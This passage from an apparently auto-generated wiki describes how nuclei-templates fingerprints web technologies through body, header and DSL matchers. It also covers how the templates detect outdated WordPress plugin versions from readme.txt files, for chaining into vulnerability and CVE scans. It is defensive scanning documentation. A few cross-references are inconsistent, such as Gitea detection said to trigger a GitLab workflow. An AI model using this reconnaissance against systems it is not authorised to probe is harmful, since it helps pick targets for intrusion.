        W3["Word Matcher: apache-airflow<br/>src=/static/pin_100.png"]
        W4["Word Matcher: gitea<br/>Powered by Gitea"]
    end

    subgraph Conditions["Condition Logic"]
        AND["condition: and<br/>Multiple signals required"]
        OR["condition: or (default)<br/>Single signal sufficient"]
    end

    REQUEST["GET {{BaseURL}}"] --> FingerprintDB

    W1 --> OR
    W2 --> AND
    W3 --> OR
    W4 --> OR

    AND --> MATCH["Technology Match"]
    OR --> MATCH
```

Each matcher is typically a word match, sometimes requiring multiple words all present (`condition: and`), sometimes only one (`condition: or`).

Sources: [http/technologies/fingerprinthub-web-fingerprints.yaml:1-100]()

### Example Word Matchers

- **Single Signal**

```yaml
- type: word
  name: 08cms
  words:
    - typeof(_08cms)
```

Detects the technology by searching for the JavaScript property `_08cms`.

- **Multiple Signals with AND**

```yaml
- type: word
  condition: and
  name: 35mail
  words:
    - "35"
    - images/mail/35pushmail.app.png
    - switchingserverpopup
```

All three terms must be present to avoid false positives on a common short term.

- **Header Inspection Example**

```yaml
- type: word
  part: header
  name: 3dcart
  words:
    - "X-Powered-By: 3dcart"
```

Detects technology based on custom HTTP header presence.

Sources: [http/technologies/fingerprinthub-web-fingerprints.yaml:26-150]()

---

## Header Inspection

HTTP headers can convey technology information explicitly, often via standard or custom headers.

### Header Detection Taxonomy

```mermaid
graph TB
    subgraph HeaderTypes["HTTP Header Categories"]
        SERVER["Server Header<br/>Apache, nginx, IIS"]
        POWERED["X-Powered-By Header<br/>PHP, ASP.NET"]
        COOKIE["Set-Cookie Header<br/>Session identifiers"]
        CUSTOM["Custom Headers<br/>X-AspNet-Version, X-Drupal-Cache"]
    end

    subgraph MatchStrategies["Matching Strategies"]
        EXACT["Exact Match<br/>Server: Caddy"]
        PARTIAL["Partial Match<br/>contains(header, 'nginx')"]
        CASE["Case-Insensitive<br/>case-insensitive: true"]
    end

    SERVER --> EXACT
    POWERED --> PARTIAL
    COOKIE --> PARTIAL
    CUSTOM --> CASE

    EXACT --> DETECT["Technology Detected"]
    PARTIAL --> DETECT
    CASE --> DETECT
```

### Server Header Examples

- **Caddy Server**

```yaml
- type: word
  part: header
  name: apilayer-caddy
  words:
    - "Server: Caddy"
```

- **Aliyun OSS**

```yaml
- type: word
  part: header
  name: aliyunoss
  words:
    - "Server: aliyunoss"
```

Sources: [http/technologies/fingerprinthub-web-fingerprints.yaml:886-891](), [http/technologies/fingerprinthub-web-fingerprints.yaml:570-574]()

### Custom Header Examples

- **Apache Cocoon**

```yaml
- type: word
  part: header
  name: apache-cocoon
  words:
    - "X-Cocoon-Version"
```

- **Apache Shiro**

```yaml
- type: word
  part: header
  name: apache-shiro
  words:
    - "Set-Cookie: rememberMe=deleteMe"
```

- **Apache Dubbo (case-insensitive)**

```yaml
- type: word
  part: header
  name: apache-dubbo
  words:
    - 'Www-Authenticate: Basic realm="dubbo"'
  case-insensitive: true
```

Sources: [http/technologies/fingerprinthub-web-fingerprints.yaml:726-730](), [http/technologies/fingerprinthub-web-fingerprints.yaml:823-827](), [http/technologies/fingerprinthub-web-fingerprints.yaml:845-850]()

---

## Matcher Condition Logic and Strategies

The fingerprinting engine utilizes flexible condition logic to optimize detection fidelity.

### Matcher Condition Logic Diagram

```mermaid
graph TB
    MATCHER["Matcher Definition"]

    subgraph ConditionTypes["Condition Operators"]
        AND["condition: and<br/>All patterns must match"]
        OR["condition: or<br/>Any pattern matches"]
        NONE["No condition<br/>Default: or"]
    end

    subgraph MultiPart["Multi-Part Matching"]
        BODY["part: body"]
        HEADER["part: header"]
        BOTH["matchers-condition: and<br/>Cross-part logic"]
    end

    subgraph Advanced["Advanced Logic"]
        NEGATIVE["negative: true<br/>Exclusion matching"]
        DSL["type: dsl<br/>Complex expressions"]
    end

    MATCHER --> ConditionTypes
    MATCHER --> MultiPart
    MATCHER --> Advanced

    AND --> EVAL["Evaluate Match"]
    OR --> EVAL
    NONE --> EVAL

    BODY --> EVAL
    HEADER --> EVAL
    BOTH --> EVAL

    NEGATIVE --> EVAL
    DSL --> EVAL
```

### Condition Examples

- **AND Condition — High Confidence**

Require all words to appear to reduce false positives.

```yaml
- type: word
  name: atlassian-jira
  words:
    - "Project Management Software"
    - "atlassian.com/software/jira"
  condition: and
  part: body
```

- **OR Condition — Broad Coverage**

Match any of the regexes or words to detect technology.

```yaml
- type: regex
  name: phpmyadmin
  regex:
    - '!\[CDATA\[[^<]*PMA_VERSION:\"([\d.]+)'
    - '(?: \| phpMyAdmin ([\d.]+)<\/title>|PMA_sendHeaderLocation\(|<link [^>]*href="[^"]*phpmyadmin\.css\.php)'
  condition: or
  part: body
```

### Multi-Matcher Condition

Combine matchers with `matchers-condition` (e.g., `or`, `and`):

```yaml
matchers-condition: or
matchers:
  - type: dsl
    dsl:
      - 'startswith(tolower(location), "http://")'
      - 'startswith(tostring(BaseURL), "https://")'
      - '(status_code == 300 || status_code == 301 || ...)'
    condition: and

  - type: dsl
    dsl:
      - 'startswith(tostring(BaseURL), "https://")'
      - 'status_code == 200'
      - 'contains(tolower(body), "<meta http-equiv=\"refresh\" content=\"0; url=http://")'
    condition: and
```

### Negative Matching

Exclude certain technologies if specific patterns are present:

```yaml
- type: word
  part: body
  words:
    - "Registration is disabled. Please contact your site administrator."
  negative: true
```

Sources: [http/technologies/tech-detect.yaml:19-50](), [http/misconfiguration/gitea-public-signup.yaml:37-39](), [http/misconfiguration/https-to-http-redirect.yaml:19-33]()

---

## DSL-Based Complex Matching

Domain Specific Language (DSL) matchers provide expressive power to specify advanced boolean logic and string operations on response parts including headers, status code, and URL.

### DSL Matcher Examples

- **HTTPS to HTTP Redirect Detection**

```yaml
- type: dsl
  dsl:
    - 'startswith(tolower(location), "http://")'
    - 'startswith(tostring(BaseURL), "https://")'
    - '(status_code == 300 || status_code == 301 || status_code == 302 || status_code == 303 || status_code == 307 || status_code == 308)'
  condition: and
```

Checks if a request over HTTPS is redirected to an HTTP location.

- **File Export Detection**

```yaml
- type: dsl
  dsl:
    - 'status_code == 200'
    - 'contains_all(header, "filename=relevanssi_log.csv", "application/download")'
    - 'contains_all(body, "user_id", "session_id")'
  condition: and
```

Confirms a response with CSV download headers and expected CSV content.

Sources: [http/misconfiguration/https-to-http-redirect.yaml:22-26](), [http/cves/2024/CVE-2024-1380.yaml:39-44]()

---

## Template Structure and Configuration

Technology detection templates follow a standard schema combining metadata, HTTP request configuration, and matcher/extractor definitions.

### Template Anatomy Table

| Section           | Purpose                              | Typical Values                                         |
|-------------------|------------------------------------|-------------------------------------------------------|
| `id:`             | Unique template identifier          | `tech-detect`, `fingerprinthub-web-fingerprints`      |
| `info.name:`      | Human-friendly name                 | `Wappalyzer Technology Detection`                     |
| `info.severity:`  | Vulnerability report severity       | `info`                                                |
| `info.tags:`      | Template classification tags        | `tech`, `favicon`                                     |
| `http.method:`    | HTTP method for request             | `GET`                                                 |
| `http.path:`      | Paths to scan                      | `["{{BaseURL}}"]`                                     |
| `http.host-redirects:` | Follow redirects                 | `true`                                                |
| `http.max-redirects:`  | Maximum redirect count           | `2`                                                   |
| `matchers-condition:`  | Global matchers condition (`or`) | `or`                                                  |

### Sample Template Skeleton

```yaml
id: tech-detect

info:
  name: Wappalyzer Technology Detection
  author: hakluke,righettod
  severity: info
  metadata:
    max-request: 1
  tags: tech

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    host-redirects: true
    max-redirects: 2

    matchers-condition: or
    matchers:
      - type: regex
        name: technology-name
        regex:
          - "pattern"
        condition: or
        part: body
```

Sources: [http/technologies/tech-detect.yaml:1-18](), [http/technologies/fingerprinthub-web-fingerprints.yaml:1-23]()

---

## Integration with Detection Workflows

Fingerprint and pattern matching templates feed higher-level orchestrated workflows that trigger technology-specific vulnerability scans and exploitation attempts.

### Detection and Workflow Chain Diagram

```mermaid
graph LR
    subgraph Detection["Technology Detection"]
        FAVICON["favicon-detect.yaml<br/>Favicon hash matching"]
        TECHDETECT["tech-detect.yaml<br/>Regex body patterns"]
        FINGERPRINT["fingerprinthub-web-fingerprints.yaml<br/>Word-based signatures"]
    end

    subgraph Results["Detection Results"]
        TECH["Technology Identified<br/>e.g., 'gitlab'"]
    end

    subgraph Workflows["Security Workflows"]
        WF["gitlab-workflow.yaml<br/>tags: gitlab"]
    end

    FAVICON --> TECH
    TECHDETECT --> TECH
    FINGERPRINT --> TECH

    TECH --> WF

    WF --> VULN["Vulnerability Templates<br/>CVE templates, misconfigs"]
```

#### Example: Gitea Detection

- Initial detection from `tech-detect.yaml` using word matcher:

```yaml
- type: word
  part: body
  words:
    - "Powered by Gitea"
    - 'content="Gitea'
  condition: or
```

- Detailed version extraction in `gitea-detect.yaml` via regex extractors:

```yaml
extractors:
  - type: regex
    part: body
    group: 1
    regex:
      - "Powered by Gitea(\\s*)Version:(\\s*)([\\d.]+)"
      - "Gitea Version: ([0-9a-z+-.~]+)"
```

The detection then activates the `gitlab-workflow.yaml` or similar to scan vulnerabilities explicitly.

Sources: [http/technologies/tech-detect.yaml:1-50](), [http/technologies/gitea-detect.yaml:1-44](), [workflows/weblogic-workflow.yaml:1-11]()

---

## Performance Optimization Patterns

Templates use efficient mechanisms to reduce scanning overhead while maintaining detection quality.

| Technique          | Implementation | Purpose                       |
|--------------------|----------------|-------------------------------|
| `stop-at-first-match` | Stops further requests after first positive match | Saves time and bandwidth |
| `max-request`        | Upper limit on request count | Limits resource consumption   |
| `matchers-condition: or` | Default short-circuit logic | Avoids unnecessary checks    |
| Multiple paths testing | Checking multiple typical paths | Increases detection coverage  |

#### Example: Multi-Path Detection

```yaml
http:
  - method: GET
    path:
      - "{{BaseURL}}/backend/login"
      - "{{BaseURL}}"

    stop-at-first-match: true

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(to_lower(body), "skeepers") && contains(to_lower(body), "login")'
        condition: and
```

Sources: [http/exposed-panels/skeepers-panel.yaml:18-30]()

---

## Common Technology Signatures

| Technology          | Detection Method | Key Signature                            | Representative Template                     |
|---------------------|------------------|----------------------------------------|---------------------------------------------|
| Apache Airflow      | Word match (body) | `<span>airflow</span>`                  | fingerprinthub-web-fingerprints.yaml       |
| Atlassian Jira      | Word match (body + and condition) | `atlassian.com/software/jira`            | tech-detect.yaml                            |
| Gitea               | Word match (body) | `Powered by Gitea`                      | tech-detect.yaml, gitea-detect.yaml         |
| phpMyAdmin          | Regex (body)      | `PMA_VERSION`                          | tech-detect.yaml                            |
| Apache Shiro        | Word match (header) | `Set-Cookie: rememberMe=deleteMe`      | fingerprinthub-web-fingerprints.yaml       |
| Next.js             | Word match (body) | `<script id="__NEXT_DATA__"`           | tech-detect.yaml                            |
| Vue.js              | Regex (body)      | `<[^>]+\sdata-v(?:ue)?-`               | tech-detect.yaml                            |
| AngularJS           | Regex (body)      | `<(?:div|html)[^>]+ng-app=`            | tech-detect.yaml                            |
| Docker (Caddy Server) | Word match (header) | `Server: Caddy`                        | fingerprinthub-web-fingerprints.yaml       |

Sources: [http/technologies/fingerprinthub-web-fingerprints.yaml:676-690](), [http/technologies/tech-detect.yaml:28-34](), [http/technologies/tech-detect.yaml:982-986](), [http/technologies/tech-detect.yaml:847-852](), [http/technologies/tech-detect.yaml:1020-1024]()

---

This completes the comprehensive overview of fingerprint and pattern matching within nuclei-templates, establishing how body content and header inspection integrate with a large-scale fingerprint database (FingerprintHub) to detect thousands of web technologies efficiently and reliably.

Sources:  
- http/technologies/tech-detect.yaml:1-113  
- http/technologies/fingerprinthub-web-fingerprints.yaml:1-150,570-891  
- http/misconfiguration/https-to-http-redirect.yaml:19-33  
- http/cves/2024/CVE-2024-1380.yaml:39-44  
- http/exposed-panels/skeepers-panel.yaml:18-30  
- http/technologies/gitea-detect.yaml:1-44  
- workflows/weblogic-workflow.yaml:1-11

---

# Page: WordPress Plugin Detection

# WordPress Plugin Detection

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/scripts/wordpress-plugins-update-requirements.txt](.github/scripts/wordpress-plugins-update-requirements.txt)
- [.github/scripts/wordpress-plugins-update.py](.github/scripts/wordpress-plugins-update.py)
- [.github/workflows/autoassign.yml](.github/workflows/autoassign.yml)
- [.github/workflows/cve2json.yml](.github/workflows/cve2json.yml)
- [.github/workflows/new-templates.yml](.github/workflows/new-templates.yml)
- [.github/workflows/readme-update.yml](.github/workflows/readme-update.yml)
- [.github/workflows/template-checksum.yml](.github/workflows/template-checksum.yml)
- [.github/workflows/template-sign.yml](.github/workflows/template-sign.yml)
- [.github/workflows/templateman.yml](.github/workflows/templateman.yml)
- [.github/workflows/templates-stats.yml](.github/workflows/templates-stats.yml)
- [.github/workflows/tests.yml](.github/workflows/tests.yml)
- [.github/workflows/wordpress-plugins-update.yml](.github/workflows/wordpress-plugins-update.yml)
- [helpers/wordpress/plugins/ad-inserter.txt](helpers/wordpress/plugins/ad-inserter.txt)
- [helpers/wordpress/plugins/advanced-custom-fields.txt](helpers/wordpress/plugins/advanced-custom-fields.txt)
- [helpers/wordpress/plugins/akismet.txt](helpers/wordpress/plugins/akismet.txt)
- [helpers/wordpress/plugins/all-in-one-seo-pack.txt](helpers/wordpress/plugins/all-in-one-seo-pack.txt)
- [helpers/wordpress/plugins/all-in-one-wp-migration.txt](helpers/wordpress/plugins/all-in-one-wp-migration.txt)
- [helpers/wordpress/plugins/amp.txt](helpers/wordpress/plugins/amp.txt)
- [helpers/wordpress/plugins/astra-sites.txt](helpers/wordpress/plugins/astra-sites.txt)
- [helpers/wordpress/plugins/autoptimize.txt](helpers/wordpress/plugins/autoptimize.txt)
- [helpers/wordpress/plugins/breadcrumb-navxt.txt](helpers/wordpress/plugins/breadcrumb-navxt.txt)
- [helpers/wordpress/plugins/breeze.txt](helpers/wordpress/plugins/breeze.txt)
- [helpers/wordpress/plugins/broken-link-checker.txt](helpers/wordpress/plugins/broken-link-checker.txt)
- [helpers/wordpress/plugins/child-theme-configurator.txt](helpers/wordpress/plugins/child-theme-configurator.txt)
- [helpers/wordpress/plugins/click-to-chat-for-whatsapp.txt](helpers/wordpress/plugins/click-to-chat-for-whatsapp.txt)
- [helpers/wordpress/plugins/code-snippets.txt](helpers/wordpress/plugins/code-snippets.txt)
- [helpers/wordpress/plugins/complianz-gdpr.txt](helpers/wordpress/plugins/complianz-gdpr.txt)
- [helpers/wordpress/plugins/cookie-notice.txt](helpers/wordpress/plugins/cookie-notice.txt)
- [helpers/wordpress/plugins/custom-css-js.txt](helpers/wordpress/plugins/custom-css-js.txt)
- [helpers/wordpress/plugins/disable-comments.txt](helpers/wordpress/plugins/disable-comments.txt)
- [helpers/wordpress/plugins/duplicate-page.txt](helpers/wordpress/plugins/duplicate-page.txt)
- [helpers/wordpress/plugins/duplicator.txt](helpers/wordpress/plugins/duplicator.txt)
- [helpers/wordpress/plugins/elementor.txt](helpers/wordpress/plugins/elementor.txt)
- [helpers/wordpress/plugins/elementskit-lite.txt](helpers/wordpress/plugins/elementskit-lite.txt)
- [helpers/wordpress/plugins/enable-media-replace.txt](helpers/wordpress/plugins/enable-media-replace.txt)
- [helpers/wordpress/plugins/essential-addons-for-elementor-lite.txt](helpers/wordpress/plugins/essential-addons-for-elementor-lite.txt)
- [helpers/wordpress/plugins/facebook-for-woocommerce.txt](helpers/wordpress/plugins/facebook-for-woocommerce.txt)
- [helpers/wordpress/plugins/fluentform.txt](helpers/wordpress/plugins/fluentform.txt)
- [helpers/wordpress/plugins/formidable.txt](helpers/wordpress/plugins/formidable.txt)
- [helpers/wordpress/plugins/forminator.txt](helpers/wordpress/plugins/forminator.txt)
- [helpers/wordpress/plugins/ga-google-analytics.txt](helpers/wordpress/plugins/ga-google-analytics.txt)
- [helpers/wordpress/plugins/google-analytics-dashboard-for-wp.txt](helpers/wordpress/plugins/google-analytics-dashboard-for-wp.txt)
- [helpers/wordpress/plugins/google-analytics-for-wordpress.txt](helpers/wordpress/plugins/google-analytics-for-wordpress.txt)
- [helpers/wordpress/plugins/google-listings-and-ads.txt](helpers/wordpress/plugins/google-listings-and-ads.txt)
- [helpers/wordpress/plugins/google-site-kit.txt](helpers/wordpress/plugins/google-site-kit.txt)
- [helpers/wordpress/plugins/gutenberg.txt](helpers/wordpress/plugins/gutenberg.txt)
- [helpers/wordpress/plugins/imagify.txt](helpers/wordpress/plugins/imagify.txt)
- [helpers/wordpress/plugins/insert-headers-and-footers.txt](helpers/wordpress/plugins/insert-headers-and-footers.txt)
- [helpers/wordpress/plugins/intuitive-custom-post-order.txt](helpers/wordpress/plugins/intuitive-custom-post-order.txt)
- [helpers/wordpress/plugins/jetpack.txt](helpers/wordpress/plugins/jetpack.txt)
- [helpers/wordpress/plugins/kadence-blocks.txt](helpers/wordpress/plugins/kadence-blocks.txt)
- [helpers/wordpress/plugins/kirki.txt](helpers/wordpress/plugins/kirki.txt)
- [helpers/wordpress/plugins/leadin.txt](helpers/wordpress/plugins/leadin.txt)
- [helpers/wordpress/plugins/limit-login-attempts-reloaded.txt](helpers/wordpress/plugins/limit-login-attempts-reloaded.txt)
- [helpers/wordpress/plugins/mailchimp-for-wp.txt](helpers/wordpress/plugins/mailchimp-for-wp.txt)
- [helpers/wordpress/plugins/mailpoet.txt](helpers/wordpress/plugins/mailpoet.txt)
- [helpers/wordpress/plugins/mainwp-child.txt](helpers/wordpress/plugins/mainwp-child.txt)
- [helpers/wordpress/plugins/malcare-security.txt](helpers/wordpress/plugins/malcare-security.txt)
- [helpers/wordpress/plugins/megamenu.txt](helpers/wordpress/plugins/megamenu.txt)
- [helpers/wordpress/plugins/meta-box.txt](helpers/wordpress/plugins/meta-box.txt)
- [helpers/wordpress/plugins/ml-slider.txt](helpers/wordpress/plugins/ml-slider.txt)
- [helpers/wordpress/plugins/newsletter.txt](helpers/wordpress/plugins/newsletter.txt)
- [helpers/wordpress/plugins/nextgen-gallery.txt](helpers/wordpress/plugins/nextgen-gallery.txt)
- [helpers/wordpress/plugins/ninja-forms.txt](helpers/wordpress/plugins/ninja-forms.txt)
- [helpers/wordpress/plugins/ocean-extra.txt](helpers/wordpress/plugins/ocean-extra.txt)
- [helpers/wordpress/plugins/official-facebook-pixel.txt](helpers/wordpress/plugins/official-facebook-pixel.txt)
- [helpers/wordpress/plugins/optinmonster.txt](helpers/wordpress/plugins/optinmonster.txt)
- [helpers/wordpress/plugins/otter-blocks.txt](helpers/wordpress/plugins/otter-blocks.txt)
- [helpers/wordpress/plugins/password-protected.txt](helpers/wordpress/plugins/password-protected.txt)
- [helpers/wordpress/plugins/photo-gallery.txt](helpers/wordpress/plugins/photo-gallery.txt)
- [helpers/wordpress/plugins/pixelyoursite.txt](helpers/wordpress/plugins/pixelyoursite.txt)
- [helpers/wordpress/plugins/polylang.txt](helpers/wordpress/plugins/polylang.txt)
- [helpers/wordpress/plugins/popup-maker.txt](helpers/wordpress/plugins/popup-maker.txt)
- [helpers/wordpress/plugins/post-smtp.txt](helpers/wordpress/plugins/post-smtp.txt)
- [helpers/wordpress/plugins/post-types-order.txt](helpers/wordpress/plugins/post-types-order.txt)
- [helpers/wordpress/plugins/premium-addons-for-elementor.txt](helpers/wordpress/plugins/premium-addons-for-elementor.txt)
- [helpers/wordpress/plugins/pretty-link.txt](helpers/wordpress/plugins/pretty-link.txt)
- [helpers/wordpress/plugins/really-simple-ssl.txt](helpers/wordpress/plugins/really-simple-ssl.txt)
- [helpers/wordpress/plugins/redirection.txt](helpers/wordpress/plugins/redirection.txt)
- [helpers/wordpress/plugins/redux-framework.txt](helpers/wordpress/plugins/redux-framework.txt)
- [helpers/wordpress/plugins/royal-elementor-addons.txt](helpers/wordpress/plugins/royal-elementor-addons.txt)
- [helpers/wordpress/plugins/safe-svg.txt](helpers/wordpress/plugins/safe-svg.txt)
- [helpers/wordpress/plugins/seo-by-rank-math.txt](helpers/wordpress/plugins/seo-by-rank-math.txt)
- [helpers/wordpress/plugins/sg-cachepress.txt](helpers/wordpress/plugins/sg-cachepress.txt)
- [helpers/wordpress/plugins/sg-security.txt](helpers/wordpress/plugins/sg-security.txt)
- [helpers/wordpress/plugins/shortcodes-ultimate.txt](helpers/wordpress/plugins/shortcodes-ultimate.txt)
- [helpers/wordpress/plugins/shortpixel-image-optimiser.txt](helpers/wordpress/plugins/shortpixel-image-optimiser.txt)
- [helpers/wordpress/plugins/simple-history.txt](helpers/wordpress/plugins/simple-history.txt)
- [helpers/wordpress/plugins/siteorigin-panels.txt](helpers/wordpress/plugins/siteorigin-panels.txt)
- [helpers/wordpress/plugins/smart-slider-3.txt](helpers/wordpress/plugins/smart-slider-3.txt)
- [helpers/wordpress/plugins/so-widgets-bundle.txt](helpers/wordpress/plugins/so-widgets-bundle.txt)
- [helpers/wordpress/plugins/sucuri-scanner.txt](helpers/wordpress/plugins/sucuri-scanner.txt)
- [helpers/wordpress/plugins/table-of-contents-plus.txt](helpers/wordpress/plugins/table-of-contents-plus.txt)
- [helpers/wordpress/plugins/tablepress.txt](helpers/wordpress/plugins/tablepress.txt)
- [helpers/wordpress/plugins/the-events-calendar.txt](helpers/wordpress/plugins/the-events-calendar.txt)
- [helpers/wordpress/plugins/translatepress-multilingual.txt](helpers/wordpress/plugins/translatepress-multilingual.txt)
- [helpers/wordpress/plugins/ultimate-addons-for-gutenberg.txt](helpers/wordpress/plugins/ultimate-addons-for-gutenberg.txt)
- [helpers/wordpress/plugins/under-construction-page.txt](helpers/wordpress/plugins/under-construction-page.txt)
- [helpers/wordpress/plugins/use-any-font.txt](helpers/wordpress/plugins/use-any-font.txt)
- [helpers/wordpress/plugins/user-role-editor.txt](helpers/wordpress/plugins/user-role-editor.txt)
- [helpers/wordpress/plugins/w3-total-cache.txt](helpers/wordpress/plugins/w3-total-cache.txt)
- [helpers/wordpress/plugins/webp-converter-for-media.txt](helpers/wordpress/plugins/webp-converter-for-media.txt)
- [helpers/wordpress/plugins/woo-cart-abandonment-recovery.txt](helpers/wordpress/plugins/woo-cart-abandonment-recovery.txt)
- [helpers/wordpress/plugins/woo-checkout-field-editor-pro.txt](helpers/wordpress/plugins/woo-checkout-field-editor-pro.txt)
- [helpers/wordpress/plugins/woocommerce-gateway-stripe.txt](helpers/wordpress/plugins/woocommerce-gateway-stripe.txt)
- [helpers/wordpress/plugins/woocommerce-payments.txt](helpers/wordpress/plugins/woocommerce-payments.txt)
- [helpers/wordpress/plugins/woocommerce-pdf-invoices-packing-slips.txt](helpers/wordpress/plugins/woocommerce-pdf-invoices-packing-slips.txt)
- [helpers/wordpress/plugins/woocommerce-services.txt](helpers/wordpress/plugins/woocommerce-services.txt)
- [helpers/wordpress/plugins/woocommerce.txt](helpers/wordpress/plugins/woocommerce.txt)
- [helpers/wordpress/plugins/wordpress-seo.txt](helpers/wordpress/plugins/wordpress-seo.txt)
- [helpers/wordpress/plugins/wp-fastest-cache.txt](helpers/wordpress/plugins/wp-fastest-cache.txt)
- [helpers/wordpress/plugins/wp-file-manager.txt](helpers/wordpress/plugins/wp-file-manager.txt)
- [helpers/wordpress/plugins/wp-google-maps.txt](helpers/wordpress/plugins/wp-google-maps.txt)
- [helpers/wordpress/plugins/wp-migrate-db.txt](helpers/wordpress/plugins/wp-migrate-db.txt)
- [helpers/wordpress/plugins/wp-optimize.txt](helpers/wordpress/plugins/wp-optimize.txt)
- [helpers/wordpress/plugins/wp-smushit.txt](helpers/wordpress/plugins/wp-smushit.txt)
- [helpers/wordpress/plugins/wp-statistics.txt](helpers/wordpress/plugins/wp-statistics.txt)
- [helpers/wordpress/plugins/wp-user-avatar.txt](helpers/wordpress/plugins/wp-user-avatar.txt)
- [helpers/wordpress/plugins/wpforms-lite.txt](helpers/wordpress/plugins/wpforms-lite.txt)
- [helpers/wordpress/plugins/wpvivid-backuprestore.txt](helpers/wordpress/plugins/wpvivid-backuprestore.txt)
- [helpers/wordpress/plugins/yith-woocommerce-compare.txt](helpers/wordpress/plugins/yith-woocommerce-compare.txt)
- [helpers/wordpress/plugins/yith-woocommerce-wishlist.txt](helpers/wordpress/plugins/yith-woocommerce-wishlist.txt)
- [http/technologies/wordpress/plugins/complianz-gdpr.yaml](http/technologies/wordpress/plugins/complianz-gdpr.yaml)
- [http/technologies/wordpress/plugins/google-sitemap-generator.yaml](http/technologies/wordpress/plugins/google-sitemap-generator.yaml)
- [http/technologies/wordpress/plugins/post-types-order.yaml](http/technologies/wordpress/plugins/post-types-order.yaml)
- [http/technologies/wordpress/plugins/simple-custom-post-order.yaml](http/technologies/wordpress/plugins/simple-custom-post-order.yaml)
- [http/technologies/wordpress/plugins/woocommerce-payments.yaml](http/technologies/wordpress/plugins/woocommerce-payments.yaml)

</details>



## Purpose and Scope

This document details the WordPress plugin detection system implemented in the nuclei-templates repository. The system tracks version information for over 84 popular WordPress plugins to facilitate detection and version auditing. Version extraction is primarily performed by parsing publicly accessible `readme.txt` files within plugin directories on target WordPress installations. These detected versions are compared against a continuously updated version database maintained by an automated daily scraping workflow.

The page covers:

- The version database format and organization
- The structure and logic of detection templates
- The extraction mechanism and version comparison
- The automated update process for the plugin version database
- Integration points with CVE templates and broader scanning workflows

For additional context on general WordPress technology detection, see [Fingerprint and Pattern Matching](#4.2). For vulnerability exploitation templates related to WordPress plugins, see [CMS-Specific Vulnerabilities](#3.4).

---

## System Architecture

The WordPress plugin detection system comprises four key components:

- **Version Database**: A set of helper text files storing the stable version per plugin (one file per plugin).
- **Detection Templates**: YAML templates that perform HTTP requests to extract and compare plugin versions.
- **Automation Workflow**: A scheduled scraper that updates the version database daily by querying the WordPress.org Plugin Directory.
- **Target WordPress Sites**: The remote targets from which plugin version data is extracted via the `readme.txt` files.

```mermaid
graph TB
    subgraph "Version Database"
        VF["helpers/wordpress/plugins/<br/>(84+ .txt files)<br/>Version per plugin"]
        WL["helpers/wordlists/<br/>wordpress-plugins.txt<br/>(thousands of plugin names)"]
    end
    
    subgraph "Detection Templates"
        DT["http/technologies/wordpress/plugins/<br/>(84+ .yaml files)<br/>Per-plugin detection logic"]
    end
    
    subgraph "Automation Workflow"
        DS["Daily Scraper Workflow<br/>.github/workflows/wordpress-plugins-update.yml"]
        WPO["wordpress.org Plugin Directory"]
    end
    
    subgraph "Target WordPress Site"
        RT["wp-content/plugins/<plugin-name>/readme.txt"]
    end
    
    WPO -->|"Scrapes latest stable versions"| DS
    DS -->|"Updates daily"| VF
    VF -->|"Referenced by detection payloads"| DT
    DT -->|"HTTP GET /readme.txt"| RT
    RT -->|"Extract stable tag via regex"| DT
    DT -->|"compare_versions() logic"| VF
    
    WL -.->|"Enumeration wordlist used for plugin discovery"| DT
```

**Sources:**
- [helpers/wordpress/plugins/mailpoet.txt:1]()
- [http/technologies/wordpress/plugins/burst-statistics.yaml:1-49]()
- [helpers/wordlists/wordpress-plugins.txt:1-1000]()

---

## Plugin Version Database Structure

The version database resides in `helpers/wordpress/plugins/` with one `.txt` file per plugin. Each file contains the current stable version as a simple version string.

| Plugin Name                | Helper File Path                           | Example Version |
|----------------------------|-------------------------------------------|-----------------|
| mailpoet                   | `helpers/wordpress/plugins/mailpoet.txt` | 5.12.12         |
| gutenberg                  | `helpers/wordpress/plugins/gutenberg.txt`| 21.2.0          |
| elementor                  | `helpers/wordpress/plugins/elementor.txt`| 3.30.3          |
| woocommerce                | `helpers/wordpress/plugins/woocommerce.txt`| 10.0.4         |
| advanced-custom-fields     | `helpers/wordpress/plugins/advanced-custom-fields.txt`| 6.4.3  |

The current set tracks 84+ popular WordPress plugins spanning categories such as:

- **E-commerce**: WooCommerce, WooCommerce Payments, WooCommerce Stripe Gateway
- **Page Builders**: Elementor, Gutenberg, Premium Addons for Elementor
- **SEO**: Yoast SEO, All in One SEO Pack, Rank Math
- **Forms**: WPForms Lite, Ninja Forms, Contact Form 7
- **Security**: Wordfence, Sucuri, Really Simple SSL
- **Performance**: Autoptimize, W3 Total Cache, WP Fastest Cache

This stable version database forms the ground truth for version comparison with detected versions on target sites.

**Sources:**
- [helpers/wordpress/plugins/mailpoet.txt:1]()
- [helpers/wordpress/plugins/gutenberg.txt:1]()
- [helpers/wordpress/plugins/elementor.txt:1]()
- [helpers/wordpress/plugins/woocommerce.txt:1]()
- [helpers/wordpress/plugins/advanced-custom-fields.txt:1]()

---

## Detection Template Structure

Each WordPress plugin detection template is defined as a YAML file in the directory:

```
http/technologies/wordpress/plugins/
```

Typically, 84+ YAML templates exist corresponding one-to-one with plugin version files. These templates perform HTTP GET requests to fetch and extract version information from `readme.txt` files of plugins on remote WordPress sites.

```mermaid
graph LR
    subgraph "YAML Template Components"
        INFO["info:<br/>- name<br/>- author<br/>- severity: info<br/>- reference URL<br/>- metadata"]
        HTTP["http:<br/>- method: GET<br/>- path<br/>- payloads<br/>- extractors<br/>- matchers"]
    end
    
    subgraph "HTTP Request Section"
        PATH["path:<br/>{{BaseURL}}/wp-content/plugins/<plugin-name>/readme.txt"]
        PAYLOAD["payloads:<br/>last_version: helpers/wordpress/plugins/<plugin-name>.txt"]
    end
    
    subgraph "Extraction Logic"
        EXT1["internal_detected_version:<br/>regex: Stable.tag"]
        EXT2["detected_version:<br/>regex: Stable.tag<br/>(user-visible in results)"]
    end
    
    subgraph "Matching Logic"
        MAT1["outdated_version matcher:<br/>compare_versions DSL"]
        MAT2["detection matcher:<br/>regex: Stable.tag presence"]
    end
    
    INFO --> HTTP
    HTTP --> PATH
    HTTP --> PAYLOAD
    HTTP --> EXT1
    HTTP --> EXT2
    HTTP --> MAT1
    HTTP --> MAT2
```

### Metadata Fields

Typical fields present in the detection templates:

| Field                | Purpose                           | Example                                       |
|----------------------|---------------------------------|-----------------------------------------------|
| `info.name`          | Descriptive plugin name         | "Burst Statistics – Privacy-Friendly Analytics for WordPress Detection" |
| `info.author`        | Template author                 | "ricardomaia"                                 |
